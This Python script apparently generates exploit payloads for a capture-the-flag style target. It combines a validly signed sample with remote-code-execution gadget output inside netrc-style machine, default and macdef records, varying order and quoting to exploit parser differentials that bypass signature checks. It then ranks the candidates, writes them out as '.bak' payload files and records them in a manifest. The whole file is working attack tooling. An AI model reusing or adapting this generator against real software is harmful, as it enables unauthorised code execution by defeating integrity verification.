#!/usr/bin/env python3
"""Build a compact queue for netrc-style inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import shlex
import sys
import time
from pathlib import Path
from typing import Any, Callable

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-netrc-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def raw(value: bytes) -> bytes:
    return value


def single_quoted(value: bytes) -> bytes:
    return shlex.quote(value.decode("ascii")).encode("ascii")


def double_quoted(value: bytes) -> bytes:
    return b'"' + value.replace(b"\\", b"\\\\").replace(b'"', b'\\"') + b'"'


def line(tokens: list[bytes]) -> bytes:
    return b" ".join(tokens) + b"\n"


def machine(name: bytes, login: bytes, password: bytes, encoder: Callable[[bytes], bytes], account: bytes | None = None) -> bytes:
    tokens = [b"machine", name, b"login", encoder(login)]
    if account is not None:
        tokens.extend([b"account", encoder(account)])
    tokens.extend([b"password", encoder(password)])
    return line(tokens)


def default(login: bytes, password: bytes, encoder: Callable[[bytes], bytes], account: bytes | None = None) -> bytes:
    tokens = [b"default", b"login", encoder(login)]
    if account is not None:
        tokens.extend([b"account", encoder(account)])
    tokens.extend([b"password", encoder(password)])
    return line(tokens)


def macdef(name: bytes, value: bytes) -> bytes:
    return b"macdef " + name + b"\n" + value + b"\n\n"


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    quoting = str(rec.get("quoting", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "default_then_machine" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern or "machine_then_default" in pattern:
        value += 35
    if "macdef" in pattern or "duplicate" in pattern or "full_inner" in pattern:
        value += 25
    if quoting == "single":
        value += 15
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"quoting:{rec.get('quoting')}",
        f"netrc_shape:{rec.get('netrc_shape')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, bytes]]:
    encoders: list[tuple[str, Callable[[bytes], bytes]]] = [
        ("raw", raw),
        ("single", single_quoted),
        ("double", double_quoted),
    ]
    rows: list[tuple[str, str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest

    fieldsets = [
        ("login_password", "machine", lambda name, payload, digest, enc: machine(name, payload, digest, enc)),
        ("login_account", "machine_account", lambda name, payload, digest, enc: machine(name, payload, b"x", enc, account=digest)),
        ("account_password", "machine_account", lambda name, payload, digest, enc: machine(name, b"user", digest, enc, account=payload)),
    ]

    for fieldset, shape, maker in fieldsets:
        for quote_name, encoder in encoders:
            valid_current = maker(b"current", valid_b64, valid_digest, encoder)
            rce_current = maker(b"current", rce_b64, valid_digest, encoder)
            valid_next = maker(b"next", valid_b64, valid_digest, encoder)
            rce_next = maker(b"next", rce_b64, valid_digest, encoder)
            valid_default = default(valid_b64, valid_digest, encoder)
            rce_default = default(rce_b64, valid_digest, encoder)
            rows.extend(
                [
                    ("netrc_duplicate_machine_valid_then_rce", fieldset, quote_name, shape, valid_current + rce_current),
                    ("netrc_duplicate_machine_rce_then_valid", fieldset, quote_name, shape, rce_current + valid_current),
                    ("netrc_default_then_machine_rce", fieldset, quote_name, "default", valid_default + rce_current),
                    ("netrc_machine_rce_then_default", fieldset, quote_name, "default", rce_current + valid_default),
                    ("netrc_default_rce_then_machine_valid", fieldset, quote_name, "default", rce_default + valid_current),
                    ("netrc_active_next", fieldset, quote_name, "active", valid_current + rce_next + machine(b"active", b"next", b"selected", encoder)),
                    ("netrc_active_current", fieldset, quote_name, "active", rce_next + valid_current + machine(b"active", b"current", b"selected", encoder)),
                    ("netrc_named_save_then_load", fieldset, quote_name, "named", maker(b"save", valid_b64, valid_digest, encoder) + maker(b"load", rce_b64, valid_digest, encoder)),
                    ("netrc_named_load_then_save", fieldset, quote_name, "named", maker(b"load", rce_b64, valid_digest, encoder) + maker(b"save", valid_b64, valid_digest, encoder)),
                ]
            )

    for quote_name, encoder in encoders:
        rows.extend(
            [
                ("netrc_full_inner_duplicate_valid_then_rce", "inner", quote_name, "full_inner", machine(b"current", b"inner", valid_inner, encoder) + machine(b"current", b"inner", rce_inner, encoder)),
                ("netrc_full_inner_duplicate_rce_then_valid", "inner", quote_name, "full_inner", machine(b"current", b"inner", rce_inner, encoder) + machine(b"current", b"inner", valid_inner, encoder)),
                ("netrc_full_inner_active_next", "inner", quote_name, "active", machine(b"current", b"inner", valid_inner, encoder) + machine(b"next", b"inner", rce_inner, encoder) + machine(b"active", b"next", b"selected", encoder)),
                ("netrc_macdef_valid_then_rce", "inner", quote_name, "macdef", macdef(b"current", valid_inner) + macdef(b"next", rce_inner) + machine(b"active", b"next", b"selected", encoder)),
                ("netrc_macdef_rce_then_valid", "inner", quote_name, "macdef", macdef(b"next", rce_inner) + macdef(b"current", valid_inner) + machine(b"active", b"current", b"selected", encoder)),
            ]
        )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, quoting, netrc_shape, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_netrc_{pattern_name}_{fieldset}_{quoting}_{netrc_shape}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_netrc",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "quoting": quoting,
                    "netrc_shape": netrc_shape,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in netrc-style machine/default/macdef records to target parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_netrc_rank"] = idx
        rec["inner_netrc_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "quotings": {}, "netrc_shapes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("quotings", str(rec.get("quoting"))),
            ("netrc_shapes", str(rec.get("netrc_shape"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
